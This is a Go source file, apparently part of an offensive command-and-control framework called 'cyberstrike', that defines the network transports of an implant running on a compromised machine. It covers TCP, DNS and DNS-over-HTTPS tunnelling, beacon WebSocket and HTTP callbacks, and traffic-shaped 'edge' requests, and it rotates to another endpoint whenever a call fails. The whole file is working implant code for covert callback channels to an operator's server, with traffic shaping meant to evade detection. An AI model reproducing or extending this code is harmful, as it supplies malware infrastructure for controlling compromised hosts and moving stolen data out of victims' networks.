package main

import (
	"context"
	"fmt"
	"net/http"
	"strings"
	"time"

	"github.com/cyberstrike/cyberstrike/internal/shaping"
)

// transportDriver isolates carrier selection and framing behind one interface
// so HTTP/WS/TCP/DoH/beacon/edge carriers (and future DNS/SMB drivers) share a
// single dispatch point. Every driver uses the client's configured outbound
// dialer (direct or proxy chain) for network egress.
type transportDriver interface {
	Name() string
	Handles(c *implantClient, ep endpointState) bool
	Post(c *implantClient, ctx context.Context, ep endpointState, path string, body []byte, header map[string]string, transportID string) ([]byte, int, error)
}

var transportDriverRegistry = []transportDriver{
	tcpTransportDriver{},
	dohTransportDriver{},
	dnsTransportDriver{},
	beaconWSTransportDriver{},
	beaconHTTPTransportDriver{},
	edgeWSTransportDriver{},
	httpWSTransportDriver{},
	edgeHTTPTransportDriver{},
	plainHTTPTransportDriver{},
}

func endpointFlags(ep endpointState) (tr string, urlIsWS, urlIsTCP, urlIsDoH bool) {
	lowerURL := strings.ToLower(ep.URL)
	tr = strings.ToLower(strings.TrimSpace(ep.Transport))
	urlIsWS = strings.HasPrefix(lowerURL, "ws://") || strings.HasPrefix(lowerURL, "wss://")
	urlIsTCP = strings.HasPrefix(lowerURL, "tcp://")
	urlIsDoH = strings.HasPrefix(lowerURL, "doh://") || strings.HasPrefix(lowerURL, "dohs://") || strings.HasPrefix(lowerURL, "doh+http://")
	return
}

func edgeWSMode(c *implantClient, ep endpointState) bool {
	_, urlIsWS, _, _ := endpointFlags(ep)
	return c.profile != nil && (ep.Transport == "ws" || ep.Transport == "wss" || ep.Transport == "edge-ws" ||
		(urlIsWS && (ep.Transport == "" || ep.Transport == "edge")))
}

func edgeHTTPMode(c *implantClient, ep endpointState) bool {
	return c.profile != nil && !edgeWSMode(c, ep) && (ep.Transport == "" || ep.Transport == "edge")
}

func wsCarrierMode(ep endpointState) bool {
	_, urlIsWS, _, _ := endpointFlags(ep)
	return ep.Transport == "ws" || ep.Transport == "wss" ||
		(urlIsWS && (ep.Transport == "" || ep.Transport == "ws" || ep.Transport == "wss"))
}

func selectTransportDriver(c *implantClient, ep endpointState) transportDriver {
	for _, d := range transportDriverRegistry {
		if d.Handles(c, ep) {
			return d
		}
	}
	return plainHTTPTransportDriver{}
}

type tcpTransportDriver struct{}

func (tcpTransportDriver) Name() string { return "tcp" }
func (tcpTransportDriver) Handles(_ *implantClient, ep endpointState) bool {
	tr, _, urlIsTCP, _ := endpointFlags(ep)
	return tr == "tcp" || (tr == "" && urlIsTCP)
}
func (tcpTransportDriver) Post(c *implantClient, ctx context.Context, ep endpointState, _ string, body []byte, _ map[string]string, transportID string) ([]byte, int, error) {
	return c.postTCP(ctx, ep, body, transportID)
}

type dohTransportDriver struct{}

func (dohTransportDriver) Name() string { return "doh" }
func (dohTransportDriver) Handles(_ *implantClient, ep endpointState) bool {
	tr, _, _, urlIsDoH := endpointFlags(ep)
	return tr == "doh" || tr == "dohs" || (tr == "" && urlIsDoH)
}
func (dohTransportDriver) Post(c *implantClient, ctx context.Context, ep endpointState, _ string, body []byte, _ map[string]string, transportID string) ([]byte, int, error) {
	return c.postDoH(ctx, ep, body, transportID)
}

type dnsTransportDriver struct{}

func (dnsTransportDriver) Name() string { return "dns" }
func (dnsTransportDriver) Handles(_ *implantClient, ep endpointState) bool {
	tr, _, _, _ := endpointFlags(ep)
	return tr == "dns" || (tr == "" && strings.HasPrefix(strings.ToLower(strings.TrimSpace(ep.URL)), "dns://"))
}
func (dnsTransportDriver) Post(c *implantClient, ctx context.Context, ep endpointState, _ string, body []byte, _ map[string]string, transportID string) ([]byte, int, error) {
	return c.postDNS(ctx, ep, body, transportID)
}

type beaconWSTransportDriver struct{}

func (beaconWSTransportDriver) Name() string { return "beacon_ws" }
func (beaconWSTransportDriver) Handles(c *implantClient, ep endpointState) bool {
	if !c.beacon {
		return false
	}
	tr, urlIsWS, _, _ := endpointFlags(ep)
	return tr == "ws" || tr == "wss" || urlIsWS
}
func (beaconWSTransportDriver) Post(c *implantClient, ctx context.Context, ep endpointState, _ string, body []byte, _ map[string]string, transportID string) ([]byte, int, error) {
	return c.postBeaconWS(ctx, ep, body, transportID)
}

type beaconHTTPTransportDriver struct{}

func (beaconHTTPTransportDriver) Name() string                                   { return "beacon_http" }
func (beaconHTTPTransportDriver) Handles(c *implantClient, _ endpointState) bool { return c.beacon }
func (beaconHTTPTransportDriver) Post(c *implantClient, ctx context.Context, ep endpointState, _ string, body []byte, header map[string]string, transportID string) ([]byte, int, error) {
	return c.postBeaconHTTP(ctx, ep, body, transportID, header)
}

type edgeWSTransportDriver struct{}

func (edgeWSTransportDriver) Name() string { return "edge_ws" }
func (edgeWSTransportDriver) Handles(c *implantClient, ep endpointState) bool {
	return edgeWSMode(c, ep)
}
func (edgeWSTransportDriver) Post(c *implantClient, ctx context.Context, ep endpointState, _ string, body []byte, _ map[string]string, transportID string) ([]byte, int, error) {
	return c.postEdgeWS(ctx, ep, body, transportID)
}

type httpWSTransportDriver struct{}

func (httpWSTransportDriver) Name() string { return "ws" }
func (httpWSTransportDriver) Handles(c *implantClient, ep endpointState) bool {
	return wsCarrierMode(ep) && !edgeHTTPMode(c, ep)
}
func (httpWSTransportDriver) Post(c *implantClient, ctx context.Context, ep endpointState, _ string, body []byte, _ map[string]string, transportID string) ([]byte, int, error) {
	return c.postWS(ctx, ep, body, transportID)
}

type edgeHTTPTransportDriver struct{}

func (edgeHTTPTransportDriver) Name() string { return "edge_http" }
func (edgeHTTPTransportDriver) Handles(c *implantClient, ep endpointState) bool {
	return edgeHTTPMode(c, ep)
}
func (edgeHTTPTransportDriver) Post(c *implantClient, ctx context.Context, ep endpointState, _ string, body []byte, header map[string]string, _ string) ([]byte, int, error) {
	shaped, err := shaping.EncodeRequest(*c.profile, c.edgeKey, c.cfg.ListenerID, c.profileVersion, body, time.Now().UTC())
	if err != nil {
		return nil, 0, err
	}
	for k, v := range header {
		shaped.Header[k] = v
	}
	urlStr := ep.URL + shaped.Path
	if shaped.Query != "" {
		urlStr += "?" + shaped.Query
	}
	data, status, err := c.postRaw(ctx, shaped.Method, urlStr, shaped.Host, shaped.Header, shaped.Body)
	if err != nil {
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: edge post: %w", err)
	}
	if status < 200 || status >= 300 {
		c.rotateEndpoint()
		return nil, status, fmt.Errorf("implant: edge response status %d", status)
	}
	decoded, err := shaping.DecodeResponsePayload(*c.profile, data)
	if err != nil {
		c.rotateEndpoint()
		return nil, status, fmt.Errorf("implant: invalid shaped response: %w", err)
	}
	return decoded, status, nil
}

type plainHTTPTransportDriver struct{}

func (plainHTTPTransportDriver) Name() string                                   { return "http" }
func (plainHTTPTransportDriver) Handles(_ *implantClient, _ endpointState) bool { return true }
func (plainHTTPTransportDriver) Post(c *implantClient, ctx context.Context, ep endpointState, path string, body []byte, header map[string]string, _ string) ([]byte, int, error) {
	urlStr := ep.URL + path
	data, status, err := c.postRaw(ctx, http.MethodPost, urlStr, "", header, body)
	if err != nil {
		c.rotateEndpoint()
		return nil, 0, err
	}
	return data, status, nil
}
